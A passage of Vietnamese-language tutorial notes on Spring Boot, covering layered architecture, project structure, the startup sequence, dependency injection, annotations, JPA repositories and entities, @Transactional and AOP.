- `@Transactional` → Spring tự wrap method bằng proxy, tự BEGIN/COMMIT/ROLLBACK
- `@Secured("ORDER_CREATE")` → Spring check quyền trước khi method chạy
- `@Cacheable` → Spring check cache trước khi method chạy
- Bạn chỉ viết business logic trong method, không trộn lẫn infrastructure code

**Tóm lại: Evolution**

```text
Plain Java (tự làm mọi thứ)
 | Vấn đề: new khắp nơi, tight coupling
 ↓
Design Patterns (Factory, Singleton, Observer...)
 | Vấn đề: vẫn phải tự wire, tự manage lifecycle
 ↓
Spring Framework (IoC Container + DI + AOP)
 | Vấn đề: config XML dài, setup phức tạp
 ↓
Spring Boot (Auto-configuration + Convention over Configuration)
 | Thêm dependency → tự chạy, application.yml → tự config.
 | Bạn focus 100% vào business logic.
```

Bạn viết: `@Service`, `@Repository`, `@Transactional`, `@Cacheable`
Spring lo: tạo object, inject, proxy, transaction, cache, security, lifecycle

Mọi thứ trong Spring (Bean, DI, IoC, Annotation, AOP, Auto-config) đều là giải pháp cho 1 vấn đề cụ thể. Không có vấn đề đó thì không cần Spring.

### 4.0b — Layered Architecture & Project Structure

Tại sao chia layers? — Mỗi layer có 1 trách nhiệm duy nhất. Thay đổi UI → chỉ sửa Controller. Đổi database → chỉ sửa Repository. Business logic ở giữa không bị [unclear].

4 Layers chính:

```text
Request từ client
    |
    v

┌─────────────────────────────────────────────┐
│ CONTROLLER Layer (Presentation)             │
│ Nhận HTTP request → validate input → gọi    │
│ Service → trả HTTP response                 │
│                                             │
│ @RestController, @GetMapping, @PostMapping  │
│ RequestDTO, ResponseDTO, @Valid             │
│                                             │
│ KHÔNG có business logic                     │
│ KHÔNG biết về database                      │
└─────────────────────────────────────────────┘
    |
    gọi
    v

┌─────────────────────────────────────────────┐
│ SERVICE Layer (Business Logic)              │
│ Xử lý business rules → orchestrate calls    │
│ tới repositories và external services       │
│                                             │
│ @Service, @Transactional                    │
│                                             │
│ KHÔNG biết về HTTP (request, response, status│
│ code). Có thể gọi từ Controller, Scheduler, │
│ Message Consumer, CLI — đều chạy được.      │
└─────────────────────────────────────────────┘
    |
    gọi
    v

┌─────────────────────────────────────────────┐
│ REPOSITORY Layer (Data Access)              │
│ CRUD operations với database                │
│                                             │
│ @Repository, JpaRepository, @Query           │
│ Entity classes, native queries              │
│                                             │
│ KHÔNG có business logic                     │
│ Chỉ biết cách đọc/ghi data                  │
└─────────────────────────────────────────────┘
    |
    v
Database (PostgreSQL, Redis, ...)
```

Layer thứ 4 — Configuration / Infrastructure:

```text
┌─────────────────────────────────────────────┐
│ CONFIG Layer (cắt ngang tất cả layers)      │
│                                             │
│ @Configuration — DataSource, Security,      │
│     CacheManager, ObjectMapper, RestTemplate│
│ @Component — Utility beans, custom filters  │
│ application.yml — External config           │
│ Exception handlers — @ControllerAdvice      │
└─────────────────────────────────────────────┘
```

Folder structure thực tế:

```text
src/main/java/com/myapp/
├── MyApplication.java                        ← Entry point (@SpringBootApplication)
│
├── config/                                   ← CONFIG LAYER
│   ├── SecurityConfig.java                   ← @Configuration: Security filter chain
│   ├── DataSourceConfig.java                 ← @Configuration: Master + Replica datasource
│   ├── CacheConfig.java                      ← @Configuration: Caffeine/Redis cache
│   └── WebConfig.java                        ← @Configuration: CORS, interceptors
│
├── controller/                               ← CONTROLLER LAYER
│   ├── UserController.java                   ← @RestController: /api/users endpoints
│   └── OrderController.java                  ← @RestController: /api/orders endpoints
│
├── service/                                  ← SERVICE LAYER
│   ├── UserService.java                      ← @Service: user business logic
│   └── OrderService.java                     ← @Service: order business logic
│
├── repository/                               ← REPOSITORY LAYER
│   ├── UserRepository.java                   ← interface extends JpaRepository
│   └── OrderRepository.java                  ← interface extends JpaRepository
│
├── entity/                                   ← DB Entities
│   ├── UserEntity.java                       ← @Entity: map tới users table
│   └── OrderEntity.java                      ← @Entity: map tới orders table
│
├── dto/                                      ← Data Transfer Objects
│   ├── request/                              ← Input DTO (validation rules)
│   │   ├── CreateUserRequest.java
│   │   └── UpdateUserRequest.java
│   └── response/                             ← Output DTO (no password, no internal fields)
│       └── UserResponse.java
│
├── mapper/                                   ← MapStruct mappers
│   └── UserMapper.java                       ← Entity ↔ DTO conversion
│
├── exception/                                ← Custom exceptions + handler
│   ├── ResourceNotFoundException.java
│   └── GlobalExceptionHandler.java           ← @RestControllerAdvice
│
└── filter/                                   ← Custom filters
    └── JwtAuthenticationFilter.java          ← OncePerRequestFilter
```

Quy tắc dependency giữa layers:

```text
Controller → Service → Repository → Database
      │           └── External Service (HTTP client, message queue)
      └── DTO (request/response)

KHÔNG ĐƯỢC:
Controller → Repository        (skip Service = logic leak)
Service → HttpServletRequest   (Service phải HTTP-agnostic)
Repository → Service           (circular, design sai)
Entity dùng trực tiếp trong Controller response (expose internal)
```

Mỗi annotation đặt ở layer nào:

| Annotation | Layer | Ý nghĩa |
|---|---|---|
| `@RestController` | Controller | Handle HTTP, return JSON |
| `@GetMapping` / `@PostMapping` | Controller | Map URL → method |
| `@Valid` / `@RequestBody` | Controller | Validate + parse input |
| `@Service` | Service | Business logic |
| `@Transactional` | Service | Transaction boundary |
| `@Repository` | Repository | Data access, exception translation |
| `@Entity` | Entity | Map tới DB table |
| `@Configuration` | Config | Define beans, setup infrastructure |
| `@Component` | Utility | Generic bean (filters, helpers, converters) |
| `@ControllerAdvice` | Exception | Global exception handling |

Request flow đầy đủ — ví dụ tạo user:

```text
1. Client: POST /api/users {"name": "John", "email": "j@x.com", "password": "123"}
2. Tomcat: nhận request → đưa vào thread pool
3. Filter: JwtAuthenticationFilter verify token → set SecurityContext
4. DispatcherServlet: match URL → UserController.createUser()
5. Controller: @Valid validate CreateUserRequest → gọi userService.create(request)
6. Service: hash password → userMapper.toEntity(request) → userRepository.save(entity)
7. Repository: Hibernate generate INSERT SQL → gửi tới PostgreSQL
8. PostgreSQL: insert row → return generated ID
9. Repository: return saved entity (với ID)
10. Service: userMapper.toResponse(entity) → return UserResponse
11. Controller: return ResponseEntity.status(201).body(userResponse)
12. Jackson: serialize UserResponse → JSON
13. Tomcat: gửi HTTP 201 + JSON body → Client
```

### 4.0c — Spring Boot Startup Sequence (A → Z)

Khi bạn chạy `./gradlew bootRun` hoặc `java -jar app.jar`, chuyện gì xảy ra?

```text
Bước 1: JVM start → load main class
    |
    v
Bước 2: main() → SpringApplication.run(MyApplication.class, args)
        Spring Boot bắt đầu bootstrap process
    |
    v
Bước 3: Đọc application.yml / application.properties
        Resolve ${} placeholders (env vars, system props)
        Xác định active profile (local, dev, prod)
        Load application-{profile}.yml override
    |
    v
Bước 4: Auto-configuration scan
        Đọc META-INF/spring/AutoConfiguration.imports
        Mỗi entry là 1 @Configuration class với @Conditional
        Ví dụ: có PostgreSQL driver trên classpath
        → DataSourceAutoConfiguration kích hoạt
        → tự tạo HikariCP DataSource bean
    |
    v
Bước 5: Component Scan
        Scan package chứa @SpringBootApplication + sub-packages
        Tìm tất cả class có: @Component, @Service, @Repository,
        @Controller, @Configuration, @RestController
        Đăng ký vào IoC container (ApplicationContext)
    |
    v
Bước 6: Bean Creation & Dependency Injection
        Tạo beans theo dependency order:
        DataSource → EntityManagerFactory → Repository → Service → Controller
```
        Constructor injection: Spring tìm bean match type → inject
        @Primary / @Qualifier nếu có nhiều candidates
    |
    v
Bước 7: Bean Post-Processing
        BeanPostProcessor scan beans:
        - Có @Transactional? → tạo proxy
        - Có @Cacheable? → tạo proxy
        - Có @Async? → tạo proxy
        - Có @Scheduled? → đăng ký scheduler
        @PostConstruct methods chạy
    |
    v
Bước 8: Flyway / Liquibase Migration
        Nếu có Flyway dependency → scan db/migration/ folder
        Chạy migration scripts chưa applied
        Cập nhật flyway_schema_history table
    |
    v
Bước 9: Embedded Web Server Start
        Tomcat (default) / Jetty / Undertow start
        Bind port (8080 hoặc custom)
        Register DispatcherServlet
        Register Filter Chain (Security, CORS, custom filters)
    |
    v
Bước 10: ApplicationReadyEvent
        App sẵn sàng nhận requests
        @EventListener(ApplicationReadyEvent.class) methods chạy
        Kubernetes readiness probe bắt đầu pass
    |
    v
Bước 11: Console Log:
        "Started MyApplication in 3.2 seconds"
        App đang listen trên port 8080
    |
    v
Sẵn sàng nhận HTTP requests
```

Nếu có lỗi, fail ở bước nào?

| Bước | Lỗi thường gặp | Nguyên nhân |
|---|---|---|
| 3 | `Could not resolve placeholder` | Env var thiếu, yml syntax sai |
| 5 | `No qualifying bean` | Class thiếu annotation, sai package (ngoài scan range) |
| 6 | `Circular dependency` | A → B → A, cần redesign hoặc `@Lazy` |
| 6 | `No qualifying bean of type X` | Thiếu dependency trong build.gradle, hoặc thiếu `@Bean` |
| 6 | `Multiple beans found` | 2+ beans cùng type, cần `@Primary` hoặc `@Qualifier` |
| 7 | `@PostConstruct exception` | Init logic lỗi (config invalid, DB unreachable) |
| 8 | `Flyway migration failed` | SQL syntax error, migration conflict |
| 9 | `Port already in use` | Port 8080 đã bị process khác dùng |
| 9 | `DataSource connection failed` | DB_HOST sai, DB chưa start, password sai |

Startup Events (theo thứ tự):

```text
ApplicationStartingEvent             - App bắt đầu, chưa làm gì
ApplicationEnvironmentPrepared       - Config đã load xong
ApplicationContextInitialized        - Context tạo xong, chưa có beans
ApplicationPreparedEvent             - Bean definitions loaded, chưa instantiate
ContextRefreshedEvent                - Tất cả beans created + injected
ServletWebServerInitializedEvent     - Tomcat started
ApplicationStartedEvent              - App started, chưa run runners
ApplicationReadyEvent                - App READY, nhận traffic (dùng cái này cho init logic)
```

`@EventListener(ApplicationReadyEvent.class)` — Chạy code SAU KHI app hoàn toàn ready: warm cache, start background jobs, health check depend...

### 4.1 — IoC Container & Dependency Injection (Deep Dive)

- Không có Spring — code thường viết thế nào:

```java
// Tự tạo dependencies → tight coupling
class OrderService {
    private UserRepository userRepo = new UserRepository();     // hard-coded
    private EmailService emailService = new EmailService();      // hard-coded
}
```

- Có Spring IoC — framework quản lý:

```java
// Spring inject dependencies → loose coupling
class OrderService {
    private final UserRepository userRepo;      // Spring tạo và inject
    private final EmailService emailService;    // Spring tạo và inject
    OrderService(UserRepository userRepo, EmailService emailService) {
        this.userRepo = userRepo;
        this.emailService = emailService;
    }
}
```

- IoC Container — `ApplicationContext` là container chính, quản lý toàn bộ lifecycle của beans
- 3 cách inject:
  - Constructor injection (recommended) — Immutable, dễ test, fail fast nếu thiếu dependency
  - Field injection (`@Autowired` trên field) — Ngắn gọn nhưng không test được dễ, hide dependencies
  - Setter injection — Dùng khi dependency optional
- Circular dependency — A depends on B, B depends on A → Spring báo lỗi. Fix: redesign, `@Lazy`, hoặc setter injection
- Tại sao DI quan trọng — Unit test: inject mock thay vì real DB. Swap implementation: dev dùng InMemoryEmailService, prod dùng SmtpEmailService

### 4.2 — Annotations — Bản đồ tổng quan

- Stereotype annotations (đánh dấu class là bean):
  - `@Component` — Generic bean, Spring scan và đăng ký vào container
  - `@Service` — Business logic layer, semantic cho `@Component`, không thêm behavior gì
  - `@Repository` — Data access layer, `@Component` + tự động translate DB exceptions thành Spring `DataAccessException`
  - `@Controller` — Web layer, handle HTTP requests, return view name
  - `@RestController` — `@Controller` + `@ResponseBody`, return JSON/XML trực tiếp
  - `@Configuration` — Class chứa `@Bean` methods, Spring xử lý đặc biệt (CGLIB proxy)

- Bean definition annotations:
  - `@Bean` — Method trong `@Configuration`, return value = bean. Dùng khi cần tùy chỉnh (DataSource, RestTemplate, ObjectMapper)
  - `@Primary` — Ưu tiên bean này khi có nhiều candidates cùng type
  - `@Qualifier("name")` — Chỉ định bean cụ thể theo tên
  - `@Scope("prototype")` — Mỗi lần inject tạo instance mới (default: singleton)
  - `@Lazy` — Chỉ tạo bean khi lần đầu tiên được dùng, không phải lúc app start

- Web annotations:
  - `@RequestMapping` / `@GetMapping` / `@PostMapping` / `@PutMapping` / `@DeleteMapping` — Map URL tới method
  - `@PathVariable` — `/users/{id}` → `@PathVariable Long id`
  - `@RequestParam` — `?name=abc` → `@RequestParam String name`
  - `@RequestBody` — Parse JSON body thành Java object
  - `@ResponseBody` — Return Java object → serialize thành JSON
  - `@ResponseStatus(HttpStatus.CREATED)` — Set HTTP status code
  - `@RequestHeader` — Đọc header value

- Validation annotations:
  - `@Valid` / `@Validated` — Trigger validation trên `@RequestBody`
  - `@NotNull`, `@NotBlank`, `@NotEmpty` — Null check, blank check, empty check
  - `@Size(min=2, max=50)` — String/collection size
  - `@Min`, `@Max` — Numeric range
  - `@Email`, `@Pattern(regexp="...")` — Format validation

- JPA annotations (xem thêm 4.7):
  - `@Entity`, `@Table`, `@Id`, `@GeneratedValue`, `@Column`
  - `@OneToMany`, `@ManyToOne`, `@ManyToMany`, `@OneToOne`
  - `@JoinColumn`, `@MappedSuperclass`

### 4.3 — Bean & Component (Deep Dive)

- Component Scan — `@SpringBootApplication` scan package chứa main class + sub-packages. Class ở package khác → không thấy
- Bean Scope:
  - Singleton (default) — 1 instance cho toàn bộ app, shared giữa mọi thread → phải thread-safe (không lưu state)
  - Prototype — Mỗi lần `@Autowired` hoặc `getBean()` tạo instance mới, Spring KHÔNG quản lý lifecycle sau tạo
  - Request — 1 instance per HTTP request, dùng cho request-scoped data
  - Session — 1 instance per HTTP session
- `@Configuration` vs `@Component` — `@Configuration` dùng CGLIB proxy, `@Bean` methods gọi lẫn nhau trả về cùng singleton instance. `@Component` thì mỗi lần gọi tạo instance mới (lite mode)
- Conditional beans — `@Profile("dev")`, `@ConditionalOnProperty(name="feature.enabled", havingValue="true")`

### 4.4 — Bean Lifecycle

- Full lifecycle:
  1. Instantiation (constructor)
  2. Dependency Injection (set dependencies)
  3. `@PostConstruct` / `afterPropertiesSet()` — Init logic (validate config, pre-load data)
  4. Ready — Bean sẵn sàng phục vụ
  5. `@PreDestroy` / `destroy()` — Cleanup (close connections, flush cache)
- Circular dependency — A → B → A. Spring detect → throw `BeanCurrentlyInCreationException`. Solutions:
  - Redesign (best): tách shared logic ra class C
  - `@Lazy`: inject proxy, resolve lúc dùng
  - Setter injection: inject sau khi constructor xong
- Init order — `@DependsOn("beanA")` ép thứ tự, nhưng hầu hết Spring tự resolve đúng
- `@PostConstruct` use cases — Validate required config values, warm-up cache, register shutdown hooks

### 4.5 — Auto-configuration

- `@SpringBootApplication` = `@Configuration` + `@EnableAutoConfiguration` + `@ComponentScan`
- Auto-config hoạt động thế nào — Spring Boot scan `META-INF/spring/AutoConfiguration.imports`, mỗi entry là 1 `@Configuration` class với `@Conditional`
- `@ConditionalOnClass` — Có class PostgreSQL driver trên classpath → auto-config DataSource
- `@ConditionalOnMissingBean` — Chưa có bean DataSource → tạo default. Đã có (bạn define) → skip
- Override auto-config — Bạn `@Bean DataSource masterDataSource()` → auto-config nhường, bạn control toàn bộ
- Debug auto-config — `--debug` flag hoặc `logging.level.org.springframework.boot.autoconfigure=DEBUG` → log nào enabled, nào disabled

### 4.6 — Property & Profile

- `application.yml` / `application.properties` — Spring đọc lúc startup
- Placeholder — `${DB_HOST:localhost}` → resolve từ env var, system property, hoặc default
- `@Value` vs `@ConfigurationProperties`:
  - `@Value("${jwt.secret}")` — Inject 1 giá trị, đơn giản nhưng scattered
  - `@ConfigurationProperties(prefix = "jwt")` — Bind nhóm config vào POJO, type-safe, validation support
- Profile:
  - `application-local.yml`, `application-dev.yml`, `application-prod.yml`
  - Active: `spring.profiles.active=local` (yml), `SPRING_PROFILES_ACTIVE=prod` (env var), `--spring.profiles.active=dev` (CLI)
  - Override chain: `application.yml` (base) → `application-{profile}.yml` (override specific properties)
  - Multi-profile: `spring.profiles.active=prod,metrics` → load cả 2

### 4.7 — Repository & Data Access Layer

- Spring Data JPA — Không cần viết SQL, define interface → Spring tự generate implementation
- Repository hierarchy:
  - `Repository<T, ID>` — Marker interface, nothing
  - `CrudRepository<T, ID>` — `save()`, `findById()`, `findAll()`, `delete()`, `count()`
  - `PagingAndSortingRepository<T, ID>` — `findAll(Pageable)`, `findAll(Sort)`
  - `JpaRepository<T, ID>` — Extends cả hai + `flush()`, `saveAndFlush()`, batch operations
- Query methods (Derived queries) — Spring parse method name thành SQL:
  - `findByEmail(String email)` → `WHERE email = ?`
  - `findByStatusAndCreatedAtAfter(String status, LocalDateTime date)` → `WHERE status = ? AND created_at > ?`
  - `findByNameContainingIgnoreCase(String name)` → `WHERE LOWER(name) LIKE LOWER('%?%')`
  - `countByStatus(String status)` → `SELECT COUNT(*) WHERE status = ?`
  - `existsByEmail(String email)` → `SELECT EXISTS(... WHERE email = ?)`
  - `deleteByStatus(String status)` → `DELETE WHERE status = ?`
- `@Query` — Custom JPQL:
  - `@Query("SELECT u FROM User u WHERE u.email = :email AND u.active = true")`
  - JPQL dùng entity/field names (Java), KHÔNG phải table/column names (SQL)
  - Positional: `?1`, Named: `:email` (recommended)
- Native Query — Viết SQL thẳng, bypass JPQL:
  - `@Query(value = "SELECT * FROM users WHERE email = :email", nativeQuery = true)`
  - Khi nào dùng: Complex query JPQL không support (window functions, DB-specific syntax, performance-critical)
  - Trade-off: Không portable (tied to DB), không validate lúc compile, manual mapping
  - `@Modifying` + `@Query` — Native UPDATE/DELETE: `@Modifying @Query(value = "UPDATE users SET status = 'INACTIVE' WHERE last_login < :date", nativeQuery = true)`
- Projection — Lấy 1 phần columns thay vì full entity:
  - Interface projection: `interface UserSummary { String getName(); String getEmail(); }`
  - `@Query("SELECT u.name as name, u.email as email FROM User u")` → return `List<UserSummary>`
- Specification (Dynamic queries) — Build query conditions runtime: search filters, optional params
- `@EntityGraph` — Control fetch strategy per query, override lazy/eager loading, giải quyết N+1

### 4.8 — Entity & JPA Mapping

- `@Entity` — Class này map tới table trong DB
- `@Table(name = "users", schema = "garage_data")` — Tên table, schema
- `@Id` — Primary key field
- `@GeneratedValue` — Auto-generate ID: `IDENTITY` (auto-increment), `UUID`, `SEQUENCE`
- `@Column` — `@Column(name = "full_name", nullable = false, unique = true, length = 100)`
- Relationships:
  - `@ManyToOne` — Nhiều orders thuộc 1 user. `@JoinColumn(name = "user_id")`. Luôn EAGER default → cẩn thận
  - `@OneToMany(mappedBy = "user")` — 1 user có nhiều orders. LAZY default. `mappedBy` = field bên owning side
  - `@ManyToMany` — Join table: `@JoinTable(name = "user_roles", joinColumns = ..., inverseJoinColumns = ...)`
  - `@OneToOne` — 1-1 mapping, share primary key hoặc foreign key
- `@MappedSuperclass` — Base class chứa common fields (id, createdAt, updatedAt), không tạo table riêng
- `@Enumerated(EnumType.STRING)` — Lưu enum dưới dạng string (KHÔNG dùng ORDINAL, thêm enum value sẽ hỏng)
- Auditing — `@CreatedDate`, `@LastModifiedDate`, `@CreatedBy`, `@LastModifiedBy` + `@EnableJpaAuditing`

### 4.9 — Controller & Service Layer

- Controller — Nhận HTTP request → gọi Service → trả response. KHÔNG chứa business logic
- Service — Business logic. KHÔNG biết về HTTP (không dùng `HttpServletRequest`). Có thể test independent
- DTO (Data Transfer Object) — Object cho request/response, tách biệt với Entity
  - Tại sao không dùng Entity trực tiếp: expose internal fields, circular reference (User ↔ Orders → infinite JSON), validation khác nhau cho create vs update
  - RequestDTO: `CreateUserRequest { name, email, password }`
  - ResponseDTO: `UserResponse { id, name, email }` (không có password)
- Exception Handling:
  - `@ExceptionHandler` — Handle exception trong 1 controller
  - `@ControllerAdvice` / `@RestControllerAdvice` — Handle exception globally, TẤT CẢ controllers
  - Custom exception: `throw new ResourceNotFoundException("User not found: " + id)`
  - Error response: `{ "status": 404, "error": "Not Found", "message": "User not found: 123" }`
- Validation flow — `@Valid @RequestBody CreateUserRequest request` → validation fail → `MethodArgumentNotValidException` → `@ExceptionHandler` → return 400 + error details
- `ResponseEntity` — `return ResponseEntity.status(HttpStatus.CREATED).body(userResponse);` → full control over status, headers, body

### 4.10 — `@Transactional` Deep Dive

- Cách hoạt động — Spring tạo proxy wrap bean, proxy: `BEGIN` → call method → `COMMIT` (nếu ok) / `ROLLBACK` (nếu exception)
- Default behavior — Rollback on unchecked exceptions (`RuntimeException`), NOT rollback on checked exceptions
- `rollbackFor` — `@Transactional(rollbackFor = Exception.class)` → rollback cả checked exceptions
- `readOnly` — `@Transactional(readOnly = true)` → hint cho JPA flush mode + route tới read replica
- `propagation` — REQUIRED (default, join existing txn), REQUIRES_NEW (tạo txn mới, suspend current), NOT_SUPPORTED (chạy ngoài txn)
- Đặt ở đâu — Service layer (recommended). KHÔNG đặt ở Controller (quá rộng) hoặc Repository (quá hẹp)
- Self-invocation trap — Method A trong class gọi method B trong cùng class → `@Transactional` trên B KHÔNG hoạt động (bypass proxy). Fix: tách ra class khác, hoặc inject self
- `@Transactional` trên private method — KHÔNG hoạt động (proxy chỉ intercept public methods)

### 4.11 — AOP (Aspect-Oriented Programming)

- Proxy pattern — Spring wrap bean bằng proxy (JDK dynamic proxy hoặc CGLIB), intercept method calls
- Cross-cutting concerns — Logging, security, transaction, caching — logic lặp lại ở nhiều nơi
- Terminology — Aspect (module), Advice (action: before/after/around), Join Point (method execution), Pointcut (expression chọn methods)
- `@Transactional` là AOP — Before advice: begin transaction. After returning: commit. After throwing: rollback
- Custom AOP:
  - Tạo annotation: `@interface LogExecutionTime`
  - Tạo Aspect: `@Aspect @Component class LoggingAspect { @Around("@annotation(LogExecutionTime)") ... }`
  - Dùng: `@LogExecutionTime public void processOrder() { ... }`
- Pitfall — Self-invocation — Gọi method trong cùng class bypass proxy → AOP không trigger. Luôn gọi qua injected bean
- Pitfall — Final class/method — CGLIB proxy tạo subclass → final class/method không proxy được
